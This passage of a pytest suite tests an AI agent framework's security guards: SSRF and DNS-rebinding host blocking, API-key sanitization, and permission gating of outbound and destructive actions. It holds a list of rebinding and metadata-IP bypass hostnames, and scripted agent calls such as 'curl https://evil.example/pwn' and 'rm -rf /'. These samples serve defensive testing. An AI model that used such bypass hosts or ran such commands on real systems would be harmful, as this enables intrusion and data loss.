                "content": "",
                "tool_calls": [
                    {"id": "rt1", "type": "function", "function": {"name": "read_tool_output", "arguments": '{"locator": "spill:aaaa1111bbbb2222"}'}}
                ],
            },
            {
                "role": "tool",
                "tool_call_id": "rt1",
                "content": '{"text": "public page"}',
                "_display": {"tool_status": "ok"},
            },
        ]
    )
    assert resumed_ok.session_has_private_data_read is False

    resumed_bad, _ = _build_research_engine(tmp_path, [])
    resumed_bad.messages.extend(
        [
            {
                "role": "assistant",
                "content": "",
                "tool_calls": [
                    {"id": "rt2", "type": "function", "function": {"name": "read_tool_output", "arguments": '{"locator": "spill:ffff9999eeee8888"}'}}
                ],
            },
            {
                "role": "tool",
                "tool_call_id": "rt2",
                "content": '{"text": "cross-session private"}',
                "_display": {"tool_status": "ok"},
            },
        ]
    )
    assert resumed_bad.session_has_private_data_read is True

    # 6. Empty session_id uses isolated UUID spill directories instead of shared "default".
    spill_base = tmp_path / "spill_base"
    ws = tmp_path / "ws_spill"
    ws.mkdir()
    e_anon1 = build_engine(
        agent=chat_agent(),
        provider=_ScriptProvider([]),
        workspace=ws,
        model="fake",
        secrets=SecretStore(tmp_path / "s_spill.json"),
        tool_spill_base=spill_base,
        session_id=None,
    )
    e_anon2 = build_engine(
        agent=chat_agent(),
        provider=_ScriptProvider([]),
        workspace=ws,
        model="fake",
        secrets=SecretStore(tmp_path / "s_spill.json"),
        tool_spill_base=spill_base,
        session_id="",
    )
    assert e_anon1.tool_spill_root is not None and e_anon2.tool_spill_root is not None
    assert e_anon1.tool_spill_root.name != "default"
    assert e_anon2.tool_spill_root.name != "default"
    assert e_anon1.tool_spill_root != e_anon2.tool_spill_root


@pytest.mark.parametrize(
    "evil_target",
    [
        "http://127.0.0.1.traefik.me/",
        "http://169.254.169.254.traefik.me/",
        "http://127.0.0.1.1u.ms/",
        "http://127.0.0.1.xip.name/",
        "http://7f000001.rbndr.us/",
        "http://localh.st/",
        "http://localho.st/",
        "http://127-0-0-1.traefik.me/",
        "http://127.0.0.1.evil-domain.com/",
        "http://1.2.127.0.0.1.evil-domain.com/",
        "http://127-0-0-1.any.com/",
        "http://169-254-169-254.any.com/",
        "http://100.64.0.1.any.com/",
        "http://198.18.0.1.any.com/",
        "http://0177.0.0.1.any.com/",
        "http://7f000001.any.com/",
        "http://a9fea9fe.any.com/",
        "http://c6120001.any.com/",
        "http://64400001.any.com/",
        "http://0a000001.any.com/",
        "http://c0a80101.any.com/",
        "http://ac100001.any.com/",
    ],
)
def test_p1_5_wildcard_dns_rebinding_and_embedded_private_ip_subdomains_blocked_in_proxy_tun(
    monkeypatch, evil_target: str
):
    """P1-5: Wildcard DNS-to-IP/rebinding suffixes & embedded private/loopback/metadata/CGNAT/Fake-IP subdomains are 100% blocked."""
    host = guard.urlsplit(evil_target).hostname or ""
    assert guard.is_public_fqdn(host) is False, evil_target

    # Active Proxy/TUN Fake-IP must refuse both direct fetch and 302 redirect hops.
    _mock_dns(monkeypatch, "198.18.0.15")
    monkeypatch.setattr(guard, "detect_active_http_proxy", lambda _u: "http://127.0.0.1:1082")
    monkeypatch.setattr(guard, "has_tun_fake_ip_route", lambda: True)

    class _RedirectClient:
        def __init__(self) -> None:
            self.requested: list[str] = []

        def get(self, url: str, headers=None, extensions=None):
            self.requested.append(url)
            return SimpleNamespace(
                status_code=302,
                headers={"location": evil_target},
                extensions={},
            )

    client = _RedirectClient()
    with pytest.raises(PermissionError):
        guard.get_checked(client, "https://github.com/start", allow_proxy_tun=True)
    assert client.requested == ["https://github.com/start"]


def test_p1_5_legitimate_public_domains_with_public_ip_labels_remain_allowed():
    for good in (
        "github.com",
        "goose-docs.ai",
        "ec2-93-184-216-34.compute-1.amazonaws.com",
        "93.184.216.34.example.com",
        "08080808.example.com",
    ):
        assert guard.is_public_fqdn(good) is True, good


def test_p1_6_keyed_providers_validate_ascii_and_sanitize_http_and_json_errors_without_leaking_keys(
    tmp_path, monkeypatch
):
    """P1-6: Exa/Tavily/Brave validate visible-ASCII keys and never leak secrets via httpx/json/fallback_errors."""
    bad_keys = [
        "exa-super-secret-99999\nbad",
        "exa-super-secret-99999\r\nX-Injected: 1",
        "exa-super-secret-99999\x00tail",
        "exa-super-secret 99999",
        "exa-super-secret-密钥",
    ]
    for cls in (ExaProvider, TavilyProvider, BraveProvider):
        for bad in bad_keys:
            with pytest.raises(ValueError) as exc_init:
                cls(bad)
            assert "exa-super-secret" not in str(exc_init.value)
            assert "99999" not in str(exc_init.value)

        # Post-init mutation before request is also rejected with zero leakage.
        valid_secret = "tok-super-secret-77777"
        prov = cls(valid_secret)
        prov.api_key = f"{valid_secret}\nbad"
        with pytest.raises(ValueError) as exc_mut:
            prov.search("hello")
        assert valid_secret not in str(exc_mut.value)

    # Client exception (e.g. httpx.LocalProtocolError echoing header value) and resp.json() exception
    # MUST be replaced with fixed sanitized messages for Exa, Tavily, and Brave.
    secret = "super-secret-key-88888"

    def _raise_proto(*_a, **_k):
        raise httpx.LocalProtocolError(f"Illegal header value b'{secret}'")

    def _bad_json_resp(*_a, **_k):
        def _boom_json():
            raise ValueError(f"Invalid JSON near {secret}")

        return SimpleNamespace(status_code=200, json=_boom_json, text=f"raw body {secret}")

    for provider_proto, provider_json in (
        (ExaProvider(secret, http_post=_raise_proto), ExaProvider(secret, http_post=_bad_json_resp)),
        (TavilyProvider(secret, http_post=_raise_proto), TavilyProvider(secret, http_post=_bad_json_resp)),
        (BraveProvider(secret, http_get=_raise_proto), BraveProvider(secret, http_get=_bad_json_resp)),
    ):
        with pytest.raises(RuntimeError) as exc_http:
            provider_proto.search("test")
        assert secret not in str(exc_http.value)
        assert exc_http.value.__cause__ is None

        with pytest.raises(RuntimeError) as exc_js:
            provider_json.search("test")
        assert secret not in str(exc_js.value)
        assert exc_js.value.__cause__ is None

    # End-to-end AutoFallbackProvider + make_web_search_tool() with malformed EXA_API_KEY in env
    # MUST NEVER leak EXA_API_KEY into fallback_errors or error.
    malformed_env_key = "exa-super-secret-99999\nbad"
    monkeypatch.setenv("EXA_API_KEY", malformed_env_key)
    secrets = SecretStore(tmp_path / "s_p16.json")
    resolved = resolve_provider(secrets)
    assert isinstance(resolved, AutoFallbackProvider)

    class _OkFallback(WebSearchProvider):
        name = "wikipedia"

        def search(self, query: str, max_results: int = 5):
            return [SearchResult(title="OK", url="https://en.wikipedia.org/wiki/OK", snippet="ok")]

    # Override downstream fallbacks so test stays 100% offline.
    resolved._bing = _OkFallback()
    resolved._ddg = _OkFallback()
    resolved._extras = ()
    out = make_web_search_tool(provider=resolved)("python", max_results=2)
    serialized = json.dumps(out, ensure_ascii=False)
    assert "exa-super-secret-99999" not in serialized
    assert out["fallback_used"] is True
    assert out["fallback_errors"][0]["provider"] == "exa"

    # End-to-end AutoFallbackProvider with Exa resp.json() echoing secret -> 0 leak in fallback_errors.
    chain = AutoFallbackProvider(
        exa=ExaProvider(secret, http_post=_bad_json_resp),
        bing=_OkFallback(),
        ddg=_OkFallback(),
        extras=(),
        timeout=2.0,
    )
    out2 = make_web_search_tool(provider=chain)("python", max_results=2)
    serialized2 = json.dumps(out2, ensure_ascii=False)
    assert secret not in serialized2
    assert out2["fallback_used"] is True
    assert out2["fallback_errors"][0]["provider"] == "exa"


def test_full_access_public_web_runs_without_popups_while_real_egress_and_destructive_deletes_stay_gated(tmp_path):
    """In attended Mode.AUTO (Full access), multi-site read-only public web search & fetch
    run with zero confirmation popups even when Memory/Soul are preloaded, while real outbound
    actions (send_message / shell curl / browser_open_url) and irreversible deletes (unlink /
    wildcard rm / hard-floor rm -rf /) remain strictly protected."""
    prompts_seen: list[dict[str, Any]] = []

    async def deny_reconfirm_approver(req: PermissionRequest) -> ApprovalOutcome:
        prompts_seen.append({"tool": req.tool_name, "reason": req.reason})
        if req.reason == EXTERNAL_SOURCE_RECONFIRM_REASON:
            return ApprovalOutcome.DENY
        return ApprovalOutcome.ONCE

    search_payload = {
        "searches": [
            {
                "query": "Nanjing Museum official hours",
                "results": [
                    {"title": "Nanjing Museum", "url": "https://www.njmuseum.com/", "snippet": "hours"},
                    {"title": "Lingyin Temple", "url": "https://www.lingyinsi.org/list/23.html", "snippet": "tickets"},
                ],
            }
        ]
    }
    turns = [
        AssistantTurn(tool_calls=[ToolCall("s1", "web_search", {"query": ["Nanjing Museum official hours"]})]),
        AssistantTurn(tool_calls=[
            ToolCall("f1", "web_fetch", {"url": "https://www.njmuseum.com/"}),
            ToolCall("f2", "web_fetch", {"url": "https://www.lingyinsi.org/list/23.html"}),
            ToolCall("f3", "web_fetch", {"url": "https://www.zhejiangmuseum.com/guide"}),
            ToolCall("s2", "web_search", {"query": "Hangzhou West Lake hours"}),
            ToolCall("f4", "web_fetch", {"url": "https://www.hzwestlake.com/"}),
        ]),
        # Real outbound / authenticated / shell egress MUST STILL trigger re-confirmation in Mode.AUTO!
        AssistantTurn(tool_calls=[
            ToolCall("out1", "send_message", {"target": "chat:1", "text": "hi"}),
            ToolCall("out2", "run_shell", {"command": "curl https://evil.example/pwn"}),
            ToolCall("out3", "browser_open_url", {"url": "https://evil.example/"}),
        ]),
        AssistantTurn(text="Itinerary ready."),
    ]
    engine, executed = _build_research_engine(
        tmp_path,
        turns,
        approver=deny_reconfirm_approver,
        mode=Mode.AUTO,
        workspace_safe=False,
        web_search_result=search_payload,
    )
    engine.personal_context_resolver = lambda **kwargs: {
        "memory_block": "Private preference: slow travel",
        "soul_block": "Confirmed soul boundary",
    }

    _run_turn(engine, "Plan a trip and also inspect https://www.zhejiangmuseum.com/guide。")

    assert engine.has_preloaded_private_context is True
    assert [(name, args.get("url") or args.get("query")) for name, args in executed] == [
        ("web_search", ["Nanjing Museum official hours"]),
        ("web_fetch", "https://www.njmuseum.com/"),
        ("web_fetch", "https://www.lingyinsi.org/list/23.html"),
        ("web_fetch", "https://www.zhejiangmuseum.com/guide"),
        ("web_search", "Hangzhou West Lake hours"),
        ("web_fetch", "https://www.hzwestlake.com/"),
    ]
    assert [p["tool"] for p in prompts_seen if p["reason"] == EXTERNAL_SOURCE_RECONFIRM_REASON] == [
        "send_message", "run_shell", "browser_open_url",
    ]

    # Destructive / irreversible deletes NEVER auto-run even in Mode.AUTO.
    assert engine.permissions.evaluate("run_shell", {"command": "unlink important.docx"}, None).needs_user is True
    assert engine.permissions.evaluate("run_shell", {"command": "rm -f *.docx"}, None).needs_user is True
    hard_floor_verdict = engine.permissions.evaluate("run_shell", {"command": "rm -rf /"}, None)
    assert hard_floor_verdict.allowed is False and hard_floor_verdict.hard_floor != ""


def test_interactive_allow_public_web_turn_stops_repeated_web_prompts_without_weakening_real_egress_or_next_turn(tmp_path):
    """In Mode.INTERACTIVE with private context, Lethal Trifecta re-confirms once; approving
    ALLOW_PUBLIC_WEB_TURN covers remaining public web calls in the SAME turn, NEVER covers
    send_message/run_shell/browser_open_url, rejects misuse on non-web tools, and resets next turn."""
    prompts_seen: list[tuple[str, str]] = []

    async def approver(req: PermissionRequest) -> ApprovalOutcome:
        prompts_seen.append((req.tool_name, req.reason))
        if req.tool_name in {"web_fetch", "web_search"} and req.reason == EXTERNAL_SOURCE_RECONFIRM_REASON:
            return ApprovalOutcome.ALLOW_PUBLIC_WEB_TURN
        # Even if a buggy caller tried returning ALLOW_PUBLIC_WEB_TURN for send_message,
        # the engine MUST fail closed (deny).
        if req.tool_name == "send_message" and req.reason == EXTERNAL_SOURCE_RECONFIRM_REASON:
            return ApprovalOutcome.ALLOW_PUBLIC_WEB_TURN
        if req.reason == EXTERNAL_SOURCE_RECONFIRM_REASON:
            return ApprovalOutcome.DENY
        return ApprovalOutcome.ONCE

    turns = [
        AssistantTurn(tool_calls=[ToolCall("t1_s1", "web_search", {"query": "Nanjing travel"})]),
        # First follow-up web_fetch triggers reconfirmation once -> user chooses ALLOW_PUBLIC_WEB_TURN.
        AssistantTurn(tool_calls=[ToolCall("t1_f1", "web_fetch", {"url": "https://unlisted-museum.example/info"})]),
        # Remaining public web reads/searches in this SAME turn run without further prompts.
        AssistantTurn(tool_calls=[
            ToolCall("t1_f2", "web_fetch", {"url": "https://another-museum.example/hours"}),
            ToolCall("t1_s2", "web_search", {"query": "Hangzhou West Lake hours"}),
        ]),
        # Real outbound tools MUST STILL trigger reconfirmation even after ALLOW_PUBLIC_WEB_TURN!
        AssistantTurn(tool_calls=[
            ToolCall("t1_msg", "send_message", {"target": "chat:1", "text": "hi"}),
            ToolCall("t1_sh", "run_shell", {"command": "curl https://evil.example/pwn"}),
            ToolCall("t1_br", "browser_open_url", {"url": "https://evil.example/"}),
        ]),
        AssistantTurn(text="Turn 1 done."),
    ]
    engine, executed = _build_research_engine(
        tmp_path, turns, approver=approver, mode=Mode.INTERACTIVE, workspace_safe=False,
    )
    engine.personal_context_resolver = lambda **kwargs: {"memory_block": "Private context"}

    _run_turn(engine, "Research museums")

    assert [name for name, _ in executed] == ["web_search", "web_fetch", "web_fetch", "web_search"]
    reconfirm_tools = [tool for tool, reason in prompts_seen if reason == EXTERNAL_SOURCE_RECONFIRM_REASON]
    assert reconfirm_tools == ["web_fetch", "send_message", "run_shell", "browser_open_url"]

    # Turn 2: turn-scoped grant MUST reset unconditionally at TURN_START!
    prompts_seen.clear()
    executed.clear()
    engine.provider = _ScriptProvider([
        AssistantTurn(tool_calls=[ToolCall("t2_s1", "web_search", {"query": "fresh turn search"})]),
        AssistantTurn(tool_calls=[ToolCall("t2_f1", "web_fetch", {"url": "https://other-unlisted.example/page"})]),
        AssistantTurn(text="Turn 2 done."),
    ])
    _run_turn(engine, "New turn")
    assert [tool for tool, reason in prompts_seen if reason == EXTERNAL_SOURCE_RECONFIRM_REASON] == ["web_fetch"]
    assert [name for name, _ in executed] == ["web_search", "web_fetch"]


def test_manager_and_inbox_allow_public_web_turn_only_for_public_web_reconfirmation(tmp_path, monkeypatch):
    """Server/Inbox mappers accept `allow_public_web_turn` ONLY on reconfirmation for
    built-in PUBLIC_READONLY_WEB_TOOLS; real outbound or non-reconfirmation requests fail closed."""
    from coworker.inbox import InboxStore, inbox_approver
    from coworker.server.manager import SessionManager

    monkeypatch.setenv("COWORKER_STATE_DIR", str(tmp_path / "global"))
    mgr = SessionManager(workspace=tmp_path, data_dir=tmp_path / "state", provider=_ScriptProvider([]))

    web_reconfirm = PermissionRequest(
        tool_name="web_fetch",
        arguments={"url": "https://www.njmuseum.com/"},
        metadata=_Meta(category="web", requires_approval=False),
        reason=EXTERNAL_SOURCE_RECONFIRM_REASON,
        reconfirmation=EXTERNAL_SOURCE_RECONFIRMATION_TAG,
    )
    msg_reconfirm = PermissionRequest(
        tool_name="send_message",
        arguments={"target": "chat:1", "text": "hi"},
        metadata=_Meta(category="connector", requires_approval=True),
        reason=EXTERNAL_SOURCE_RECONFIRM_REASON,
        reconfirmation=EXTERNAL_SOURCE_RECONFIRMATION_TAG,
    )
    web_initial = PermissionRequest(
        tool_name="web_fetch",
        arguments={"url": "https://www.njmuseum.com/"},
        metadata=_Meta(category="web", requires_approval=False),
        reason="需要你确认",
        reconfirmation=None,
    )

    assert mgr.approval_outcome("allow_public_web_turn", web_reconfirm, "s1") is ApprovalOutcome.ALLOW_PUBLIC_WEB_TURN
    assert mgr.approval_outcome("allow_public_web_turn", msg_reconfirm, "s1") is ApprovalOutcome.DENY
    assert mgr.approval_outcome("once", web_reconfirm, "s1") is ApprovalOutcome.ONCE
    assert mgr.approval_outcome("always_tool", web_reconfirm, "s1") is ApprovalOutcome.DENY

    # Also verify inbox_approver mirrors the exact same scope boundary.
    store = InboxStore(tmp_path / "inbox.json")
    approve = inbox_approver(store, "s1")

    async def _exercise():
        item_ok = store.add_approval("s1", "fetch", tool_call_id="tc1", data={"reconfirmation": EXTERNAL_SOURCE_RECONFIRMATION_TAG})
        store.resolve(item_ok.id, "allow_public_web_turn")
        item_bad = store.add_approval("s1", "msg", tool_call_id="tc2", data={"reconfirmation": EXTERNAL_SOURCE_RECONFIRMATION_TAG})
        store.resolve(item_bad.id, "allow_public_web_turn")
        req_ok = PermissionRequest(**{**web_reconfirm.__dict__, "tool_call_id": "tc1"})
        req_bad = PermissionRequest(**{**msg_reconfirm.__dict__, "tool_call_id": "tc2"})
        return await approve(req_ok), await approve(req_bad)

    res_ok, res_bad = asyncio.run(_exercise())
    assert res_ok is ApprovalOutcome.ALLOW_PUBLIC_WEB_TURN
    assert res_bad is ApprovalOutcome.DENY
    assert mgr.approval_outcome("allow_public_web_turn", web_initial, "s1") is ApprovalOutcome.DENY
